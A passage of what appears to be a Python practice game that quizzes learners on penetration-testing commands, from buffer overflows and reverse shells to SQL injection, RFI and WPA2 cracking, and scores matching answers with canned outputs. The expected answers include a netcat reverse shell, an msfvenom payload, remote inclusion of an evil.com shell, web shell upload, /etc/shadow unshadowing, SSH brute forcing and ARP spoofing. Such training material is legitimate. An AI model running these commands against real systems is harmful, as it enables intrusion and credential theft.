    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 31: Buffer Overflow Exploitation" + Style.RESET_ALL)
        print("Your task is to exploit a buffer overflow vulnerability.")
        print(Fore.YELLOW + "Hint: Use a fuzzing tool to identify the overflow point." + Style.RESET_ALL)
        cmd1 = "python3 bof_fuzzer.py"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Overflow point identified at 128 bytes." + Style.RESET_ALL)
            print("Now, create a payload using msfvenom.")
            cmd2 = "msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.31 LPORT=4444 -f python"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Payload generated successfully." + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 32: Social Engineering & Impersonation
def host_thirty_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 32: Social Engineering & Impersonation" + Style.RESET_ALL)
        print("Your task is to gain access to a system by impersonating someone.")
        print(Fore.YELLOW + "Hint: Craft a convincing email to the sysadmin requesting a password reset." + Style.RESET_ALL)
        cmd1 = "python3 craft_email.py"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Email sent. Password reset received." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 33: Reverse Shell Establishment
def host_thirty_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 33: Reverse Shell Establishment" + Style.RESET_ALL)
        print("Your task is to establish a reverse shell connection.")
        print(Fore.YELLOW + "Hint: Use Netcat to set up the listener." + Style.RESET_ALL)
        cmd1 = "nc -lvp 4444"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Listener set up on port 4444." + Style.RESET_ALL)
            print("Now, execute the reverse shell command on the target machine.")
            cmd2 = "nc 192.168.1.33 4444 -e /bin/sh"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Reverse shell established!" + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 34: Password Cracking
def host_thirty_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 34: Password Cracking" + Style.RESET_ALL)
        print("Your task is to crack hashed passwords.")
        print(Fore.YELLOW + "Hint: Use a password cracking tool like John the Ripper." + Style.RESET_ALL)
        cmd1 = "john --wordlist=rockyou.txt hashes.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Passwords cracked successfully!" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 35: Privilege Escalation via Misconfigured Sudo
def host_thirty_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 35: Privilege Escalation via Misconfigured Sudo" + Style.RESET_ALL)
        print("Your task is to escalate privileges on a Linux machine using a misconfigured sudo.")
        print(Fore.YELLOW + "Hint: Use 'sudo -l' to list the allowed commands." + Style.RESET_ALL)
        cmd1 = "sudo -l"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: User may run the following commands: (root) NOPASSWD: /usr/bin/vim" + Style.RESET_ALL)
            print("Now, escalate privileges using the allowed command.")
            cmd2 = "sudo vim -c ':!bash'"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Root shell obtained!" + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 36: Data Exfiltration
def host_thirty_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 36: Data Exfiltration" + Style.RESET_ALL)
        print("Your task is to exfiltrate sensitive data from a target system.")
        print(Fore.YELLOW + "Hint: Use SCP to transfer files securely." + Style.RESET_ALL)
        cmd1 = "scp user@192.168.1.36:/path/to/data.txt ."
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Data file transferred successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 37: Man-in-the-Middle Attack
def host_thirty_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 37: Man-in-the-Middle Attack" + Style.RESET_ALL)
        print("Your task is to perform a Man-in-the-Middle attack to capture sensitive data.")
        print(Fore.YELLOW + "Hint: Use ARP spoofing to redirect traffic." + Style.RESET_ALL)
        cmd1 = "arpspoof -i eth0 -t 192.168.1.1 192.168.1.37"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: ARP spoofing successful. Traffic redirected." + Style.RESET_ALL)
            print("Now, capture the traffic using Wireshark or tcpdump.")
            cmd2 = "tcpdump -i eth0 -w mitm.pcap"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Traffic captured and saved to mitm.pcap." + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 38: SQL Injection
def host_thirty_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 38: SQL Injection" + Style.RESET_ALL)
        print("Your task is to exploit an SQL Injection vulnerability to dump the database.")
        print(Fore.YELLOW + "Hint: Use a tool like sqlmap to automate the exploitation." + Style.RESET_ALL)
        cmd1 = "sqlmap -u 'http://192.168.1.38/vuln_page.php?id=1' --dump"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Database dumped successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 39: Enumerating LDAP
def host_thirty_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 39: Enumerating LDAP" + Style.RESET_ALL)
        print("Your task is to enumerate an LDAP server to find sensitive information.")
        print(Fore.YELLOW + "Hint: Use ldapsearch to query the LDAP server." + Style.RESET_ALL)
        cmd1 = "ldapsearch -x -h 192.168.1.39 -b 'dc=example,dc=com'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: LDAP entries enumerated successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 40: Exploiting WebLogic Server
def host_forty():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 40: Exploiting WebLogic Server" + Style.RESET_ALL)
        print("Your task is to exploit a vulnerable Oracle WebLogic Server.")
        print(Fore.YELLOW + "Hint: Use a known RCE exploit for WebLogic Server." + Style.RESET_ALL)
        cmd1 = "python3 weblogic_rce.py 192.168.1.40"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Exploit successful! You have gained remote access." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 41: Exploiting WordPress Vulnerabilities
def host_forty_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 41: Exploiting WordPress Vulnerabilities" + Style.RESET_ALL)
        print("Your task is to exploit vulnerabilities in a WordPress site.")
        print(Fore.YELLOW + "Hint: Use WPScan to enumerate vulnerabilities." + Style.RESET_ALL)
        cmd1 = "wpscan --url http://192.168.1.41"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Vulnerabilities enumerated. CVE-2021-1234 discovered." + Style.RESET_ALL)
            print("Now, exploit the vulnerability using Metasploit.")
            cmd2 = "msfconsole -q -x 'use exploit/multi/http/wp_cve_2021_1234; set RHOSTS 192.168.1.41; run'"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Exploit successful! Shell access granted." + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 42: Decompiling Java Bytecode
def host_forty_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 42: Decompiling Java Bytecode" + Style.RESET_ALL)
        print("Your task is to decompile a Java .class file to understand its logic.")
        print(Fore.YELLOW + "Hint: Use a tool like jd-gui for decompilation." + Style.RESET_ALL)
        cmd1 = "jd-gui target.class"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Decompiled source code available." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 43: Cracking ZIP File Password
def host_forty_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 43: Cracking ZIP File Password" + Style.RESET_ALL)
        print("Your task is to crack the password of a ZIP file.")
        print(Fore.YELLOW + "Hint: Use fcrackzip with a wordlist." + Style.RESET_ALL)
        cmd1 = "fcrackzip -u -D -p 'rockyou.txt' secret.zip"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Password cracked! The password is '123456'." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 44: Exploiting Weak SNMP Configurations
def host_forty_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 44: Exploiting Weak SNMP Configurations" + Style.RESET_ALL)
        print("Your task is to exploit weak SNMP configurations to gather information.")
        print(Fore.YELLOW + "Hint: Use snmpwalk to query the SNMP service." + Style.RESET_ALL)
        cmd1 = "snmpwalk -v2c -c public 192.168.1.44"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: SNMP data gathered successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 45: Discovering Hidden Directories in Web Servers
def host_forty_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 45: Discovering Hidden Directories in Web Servers" + Style.RESET_ALL)
        print("Your task is to discover hidden directories on a web server.")
        print(Fore.YELLOW + "Hint: Use a tool like Dirbuster or dirb." + Style.RESET_ALL)
        cmd1 = "dirb http://192.168.1.45/"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Hidden directory '/admin' discovered." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 46: Wireless Network Cracking
def host_forty_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 46: Wireless Network Cracking" + Style.RESET_ALL)
        print("Your task is to crack the password of a WPA2 wireless network.")
        print(Fore.YELLOW + "Hint: Use airodump-ng to capture the handshake." + Style.RESET_ALL)
        cmd1 = "airodump-ng wlan0 -w capture"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Handshake captured." + Style.RESET_ALL)
            print("Now, use aircrack-ng to crack the password.")
            cmd2 = "aircrack-ng capture-01.cap -w rockyou.txt"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Password cracked! The password is 'password123'." + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 47: OS Fingerprinting
def host_forty_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 47: OS Fingerprinting" + Style.RESET_ALL)
        print("Your task is to determine the operating system of a target host.")
        print(Fore.YELLOW + "Hint: Use nmap for OS detection." + Style.RESET_ALL)
        cmd1 = "nmap -O 192.168.1.47"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: OS detected as Linux 4.4." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 48: Local File Inclusion (LFI)
def host_forty_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 48: Local File Inclusion (LFI)" + Style.RESET_ALL)
        print("Your task is to exploit a Local File Inclusion vulnerability.")
        print(Fore.YELLOW + "Hint: Use the ../ sequence to traverse directories." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.48/vuln.php?file=../../etc/passwd'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: /etc/passwd file contents displayed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 49: Remote File Inclusion (RFI)
def host_forty_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 49: Remote File Inclusion (RFI)" + Style.RESET_ALL)
        print("Your task is to exploit a Remote File Inclusion vulnerability.")
        print(Fore.YELLOW + "Hint: Include a remote PHP shell URL." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.49/vuln.php?file=http://evil.com/shell.php'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Remote PHP shell executed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 50: Web Shell Upload and Execution
def host_fifty():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 50: Web Shell Upload and Execution" + Style.RESET_ALL)
        print("Your task is to upload and execute a web shell on a vulnerable server.")
        print(Fore.YELLOW + "Hint: Use curl to upload the web shell." + Style.RESET_ALL)
        cmd1 = "curl -F 'file=@webshell.php' http://192.168.1.50/upload.php"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Web shell uploaded successfully." + Style.RESET_ALL)
            print("Now, navigate to the web shell URL and execute a command.")
            cmd2 = "curl 'http://192.168.1.50/uploads/webshell.php?cmd=id'"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: uid=33(www-data) gid=33(www-data) groups=33(www-data)" + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 51: Brute-Forcing SSH
def host_fifty_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 51: Brute-Forcing SSH" + Style.RESET_ALL)
        print("Your task is to brute-force SSH credentials.")
        print(Fore.YELLOW + "Hint: Use Hydra for SSH brute-forcing." + Style.RESET_ALL)
        cmd1 = "hydra -l root -P rockyou.txt ssh://192.168.1.51"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Credentials found! root:password" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 52: DNS Enumeration
def host_fifty_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 52: DNS Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate DNS records of a target domain.")
        print(Fore.YELLOW + "Hint: Use a tool like dnsenum." + Style.RESET_ALL)
        cmd1 = "dnsenum example.com"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Various DNS records found, including A, CNAME, and MX." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 53: Password Cracking with John the Ripper
def host_fifty_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 53: Password Cracking with John the Ripper" + Style.RESET_ALL)
        print("Your task is to crack password hashes using John the Ripper.")
        print(Fore.YELLOW + "Hint: First, unshadow the passwd and shadow files." + Style.RESET_ALL)
        cmd1 = "unshadow /etc/passwd /etc/shadow > unshadowed.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Unshadowed file created." + Style.RESET_ALL)
            print("Now, use John the Ripper to crack the passwords.")
            cmd2 = "john unshadowed.txt"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Passwords cracked! user1:123456" + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 54: Exploiting Buffer Overflow
def host_fifty_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 54: Exploiting Buffer Overflow" + Style.RESET_ALL)
        print("Your task is to exploit a buffer overflow vulnerability.")
        print(Fore.YELLOW + "Hint: Use a Python script to send a payload." + Style.RESET_ALL)
        cmd1 = "python3 buffer_overflow_exploit.py"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Exploit successful! Shell access granted." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 55: Privilege Escalation
def host_fifty_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 55: Privilege Escalation" + Style.RESET_ALL)
        print("Your task is to escalate your privileges on the target system.")
        print(Fore.YELLOW + "Hint: Use a tool like BeRoot to find potential privilege escalation vectors." + Style.RESET_ALL)
        cmd1 = "beroot"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Potential privilege escalation vector found! Exploit it now." + Style.RESET_ALL)
            cmd2 = "python3 privesc_exploit.py"
            user_input = ask("kali@try-harder:~$ ")
            if check(user_input, cmd2):
                print(Fore.GREEN + "Output: Privilege escalation successful! You are now root." + Style.RESET_ALL)
                points += 1
                break
            else:
                print(Fore.RED + "Try Harder" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 56: Web Application Firewall (WAF) Bypass
def host_fifty_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 56: Web Application Firewall (WAF) Bypass" + Style.RESET_ALL)
        print("Your task is to bypass a WAF to exploit a web vulnerability.")
        print(Fore.YELLOW + "Hint: Use SQLmap with WAF bypass techniques." + Style.RESET_ALL)
        cmd1 = "sqlmap --url='http://192.168.1.56/vuln.php?id=1' --tamper='between,randomcase,space2comment'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: WAF bypassed. Database dumped." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 57: Active Directory Enumeration
def host_fifty_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 57: Active Directory Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate users and groups in an Active Directory environment.")
        print(Fore.YELLOW + "Hint: Use tools like PowerView or BloodHound." + Style.RESET_ALL)
        cmd1 = "Invoke-UserHunter"
        user_input = ask("PS > ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Active Directory users and groups enumerated." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 58: SQL Injection
def host_fifty_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 58: SQL Injection" + Style.RESET_ALL)
        print("Your task is to exploit a SQL Injection vulnerability to dump the database.")
        print(Fore.YELLOW + "Hint: Use SQLmap." + Style.RESET_ALL)
        cmd1 = "sqlmap --url='http://192.168.1.58/vuln.php?id=1' --dump"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Database dumped successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 59: Cross-Site Scripting (XSS)
def host_fifty_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 59: Cross-Site Scripting (XSS)" + Style.RESET_ALL)
        print("Your task is to exploit a stored Cross-Site Scripting vulnerability.")
        print(Fore.YELLOW + "Hint: Use Burp Suite to capture and modify the HTTP request." + Style.RESET_ALL)
        cmd1 = "burpsuite"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Stored XSS payload injected successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 60: XML External Entity (XXE) Attacks
def host_sixty():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 60: XML External Entity (XXE) Attacks" + Style.RESET_ALL)
        print("Your task is to exploit an XML External Entity vulnerability to read sensitive files.")
        print(Fore.YELLOW + "Hint: Use a specially crafted XML payload." + Style.RESET_ALL)
        cmd1 = "curl -X POST --data @xxe_payload.xml http://192.168.1.60/xxe"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Sensitive files read successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 61: Server Side Request Forgery (SSRF)
def host_sixty_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 61: Server Side Request Forgery (SSRF)" + Style.RESET_ALL)
        print("Your task is to exploit an SSRF vulnerability to access an internal service.")
        print(Fore.YELLOW + "Hint: Use curl to send a crafted HTTP request." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.61/request.php?url=http://127.0.0.1:8080/admin'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Internal admin panel accessed successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 62: Race Condition Exploits
def host_sixty_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 62: Race Condition Exploits" + Style.RESET_ALL)
        print("Your task is to exploit a race condition vulnerability.")
        print(Fore.YELLOW + "Hint: Use a Python script to simultaneously send multiple requests." + Style.RESET_ALL)
        cmd1 = "python3 race_condition_exploit.py"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Race condition exploited! Resource accessed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 63: HTTP Header Injection
def host_sixty_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 63: HTTP Header Injection" + Style.RESET_ALL)
        print("Your task is to inject malicious headers into an HTTP response.")
        print(Fore.YELLOW + "Hint: Use curl with a manipulated Host header." + Style.RESET_ALL)
        cmd1 = "curl -H 'Host: evil.com' http://192.168.1.63"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Malicious header injected successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 64: Cookie Manipulation
def host_sixty_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 64: Cookie Manipulation" + Style.RESET_ALL)
        print("Your task is to manipulate a cookie to bypass authentication.")
        print(Fore.YELLOW + "Hint: Use a browser's developer tools to edit cookies." + Style.RESET_ALL)
        cmd1 = "Edit cookie 'auth' to 'admin'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1, ignore_case=True):
            print(Fore.GREEN + "Output: Authentication bypassed successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 65: URL Redirection
def host_sixty_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 65: URL Redirection" + Style.RESET_ALL)
        print("Your task is to exploit a URL redirection vulnerability.")
        print(Fore.YELLOW + "Hint: Use curl to send a manipulated redirect URL." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.65/redirect.php?url=http://evil.com'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: URL redirection exploited! Users sent to evil.com." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 66: LDAP Injection
def host_sixty_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 66: LDAP Injection" + Style.RESET_ALL)
        print("Your task is to exploit an LDAP Injection vulnerability to enumerate users.")
        print(Fore.YELLOW + "Hint: Use a tool like JXplorer." + Style.RESET_ALL)
        cmd1 = "jxplorer -l 'ldap://192.168.1.66' -u 'cn=admin,dc=example,dc=com' -p 'password'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: LDAP users enumerated successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 67: Remote File Inclusion (RFI)
def host_sixty_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 67: Remote File Inclusion (RFI)" + Style.RESET_ALL)
        print("Your task is to exploit a Remote File Inclusion vulnerability.")
        print(Fore.YELLOW + "Hint: Use curl to send a crafted request." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.67/vuln.php?file=http://evil.com/shell.php'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Remote file included. Shell access gained." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 68: Social Engineering Attacks
def host_sixty_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 68: Social Engineering Attacks" + Style.RESET_ALL)
        print("Your task is to perform a social engineering attack to gather sensitive information.")
        print(Fore.YELLOW + "Hint: Use SET (Social-Engineer Toolkit)." + Style.RESET_ALL)
        cmd1 = "setoolkit"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Sensitive information gathered successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 69: OS Command Injection
def host_sixty_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 69: OS Command Injection" + Style.RESET_ALL)
        print("Your task is to exploit an OS Command Injection vulnerability.")
        print(Fore.YELLOW + "Hint: Use curl to send a crafted HTTP request." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.69/cmd.php?cmd=id'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Command executed. uid=0(root) gid=0(root)" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

#Host 70: Eavesdropping/Traffic Interception
def host_seventy():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 70: Eavesdropping/Traffic Interception" + Style.RESET_ALL)
        print("Your task is to intercept and analyze network traffic.")
        print(Fore.YELLOW + "Hint: Use Wireshark or tcpdump." + Style.RESET_ALL)
        cmd1 = "wireshark"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
